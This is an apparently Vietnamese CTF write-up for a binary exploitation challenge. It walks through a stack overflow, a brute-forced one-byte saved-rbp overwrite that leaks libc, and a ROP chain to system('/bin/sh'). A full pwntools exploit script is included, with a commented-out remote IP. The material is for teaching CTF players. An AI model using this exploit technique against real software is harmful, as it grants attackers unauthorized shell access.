# kcsc_recruitment---Write-up-----KCSC Recruitment 2027
Hướng dẫn cách giải bài kcsc_recruitment cho anh em mới chơi pwnable.

**Author:** Nguyễn Cao Nhân aka Nhân Sigma

**Category:** Binary Exploitation

## 1. Mục tiêu

Đầu tiên là tìm bug

```C
ssize_t read_feedback()
{
  char buf[192]; // [rsp+0h] [rbp-C0h] BYREF

  return read(0, buf, 200uLL);      // BOF v1
}
```

```C
ssize_t confirm()
{
  char v1[192]; // [rsp+0h] [rbp-C0h] BYREF

  return input(v1, 232uLL);        // BOF v2
}
```

Với bài full checksec trừ canary thì với nhiêu đây làm sao leak được gì ? Chẹp chẹp, ngồi xuống đây, để ta kể cho con nghe về 1 huyền thoại tên là `saved rbp`. 

Như các bạn đã biết thì khi ta nhảy vào 1 hàm con bất kì thì `rbp` của thằng cha sẽ được ghi vào `rbp` của thằng con. Lúc này ta hãy nhìn xem thằng cha code như nào

```C
ssize_t show_profile()
{
  char s[32]; // [rsp+0h] [rbp-C0h] BYREF
  char v2[32]; // [rsp+20h] [rbp-A0h] BYREF
  char v3[64]; // [rsp+40h] [rbp-80h] BYREF
  char v4[64]; // [rsp+80h] [rbp-40h] BYREF

  memset(s, 0, 192uLL);
  strcpy(s, "guest");
  strcpy(v2, "guest@kscs.local");
  strcpy(v3, "pwn player");
  strcpy(v4, "hello");
  printf("Feedback: ");
  read_feedback();
  puts("Ho so cua ban:");
  printf("  Ten    : %s\n", s);
  printf("  Email  : %s\n", v2);
  printf("  Bio    : %s\n", v3);
  printf("  Ghi chu: %s\n", v4);
  printf("Xac nhan: ");
  return confirm();
}
```

Nó sẽ in ra hàng loạt các biến. Mà các biến đó đều dùng `rbp` làm tham số, ví dụ `s` sẽ là `rbp - 0xC0`,... Vậy nếu ta thay `rbp` của thằng này thành 1 thằng khác thì sao ? Thì nó sẽ in ra, lỡ hên leak được **Libc** thì bú. Vậy suy ra đây là 1 bài brute force.

Nó sẽ nhảy vào `read_feedback()`, mà thằng này ghi vừa đủ vào `saved rbp`, tức là ta sẽ sửa `rbp` của nó. Nhưng có biết **Stack** đâu mà sửa ? Vậy thì ghi đè 1 byte thành `80` thôi.

Sau khi ghi đè xong thì lúc quay lại `main()` thì `rbp` đã là fake rồi nên `printf()` sẽ in random. Lúc này ta sẽ cho vô vòng lặp đến khi gặp **Libc** thì out ra. Có **Libc** thì sang `confirm()` ghi chuỗi ROPchain `system(/bin/sh)` là xong.

## 2. Cách thực thi

Đầu tiên mình sẽ kiểm tra stack frame của thằng `read_feedback()`.

<img width="1297" height="547" alt="image" src="https://github.com/user-attachments/assets/3ec4dada-4f1c-47e2-8255-a63e7836a7b3" />

Đây là stack frame của nó, giờ mình thử sửa byte cuối của rbp = 80 thì sẽ ra sao

<img width="1171" height="595" alt="image" src="https://github.com/user-attachments/assets/d667bbd5-f517-4eed-a6f5-f062ef38fecd" />

Đây là sau khi mình sửa thành 80 và nó quay về lại `main()`, lúc này thì nó sẽ khá random, mình đã chạy tay thử 10-15 lần là đúc kết ra được phần code như sau

```Python
while ( True ):
    p = process('./chall_patched')
    # p = remote('62.171.183.36', 30016)
    p.sendafter(b'Feedback: ', b'A' * 192 + b'\x08')

    p.recvuntil(b'  Ten    : ')
    leak_libc = u64(p.recv(6) + b'\x00\x00')
    log.success(f'Leak Libc : {hex(leak_libc)}')
    libc.address = leak_libc - 0x87eba
    log.success(f'Libc Base : {hex(libc.address)}')

    Is_libc = ( libc.address % 0x1000 == 0 )

    if Is_libc:
        break

    p.close()
```

Ở đây có khá nhiều libc, mình chọn đại 1 cái và chạy đến khi nào ra thì thôi. Sau khi có được **Libc** thì ta sẽ nhảy vào `confirm()` ghi ROPchain là ok

```Python
binsh = next(libc.search(b"/bin/sh\x00"))
system = libc.symbols['system']

payload = b'A' * 192
payload += p64(0xdeadbeef)
payload += p64(libc.address + 0x10f84b)
payload += p64(binsh)
payload += p64(libc.address + 0x28a92)
payload += p64(system)

p.sendafter(b'Xac nhan: ', payload)
```

<img width="1127" height="162" alt="image" src="https://github.com/user-attachments/assets/b1c5afda-7135-4e0c-9c1d-31b9b3056801" />

Không hiểu sao local thì bị lỗi như vậy nhưng server thì không sao, thôi thì cũng có get shell là ok rồi 🐧.

Mình đánh giá bài này là Silver Flag/10.

<img width="367" height="234" alt="image" src="https://github.com/user-attachments/assets/010ef453-bdc5-4f83-8cb6-1138b05e8980" />

## 3. Exploit

```Python
from pwn import *

exe = ELF("chall_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

context.binary = exe

while ( True ):
    p = process('./chall_patched')
    # p = remote('62.171.183.36', 30016)
    p.sendafter(b'Feedback: ', b'A' * 192 + b'\x08')

    p.recvuntil(b'  Ten    : ')
    leak_libc = u64(p.recv(6) + b'\x00\x00')
    log.success(f'Leak Libc : {hex(leak_libc)}')
    libc.address = leak_libc - 0x87eba
    log.success(f'Libc Base : {hex(libc.address)}')

    Is_libc = ( libc.address % 0x1000 == 0 )

    if Is_libc:
        break

    p.close()

binsh = next(libc.search(b"/bin/sh\x00"))
system = libc.symbols['system']

payload = b'A' * 192
payload += p64(0xdeadbeef)
payload += p64(libc.address + 0x10f84b)
payload += p64(binsh)
payload += p64(libc.address + 0x28a92)
payload += p64(system)

p.sendafter(b'Xac nhan: ', payload)

p.interactive()
```
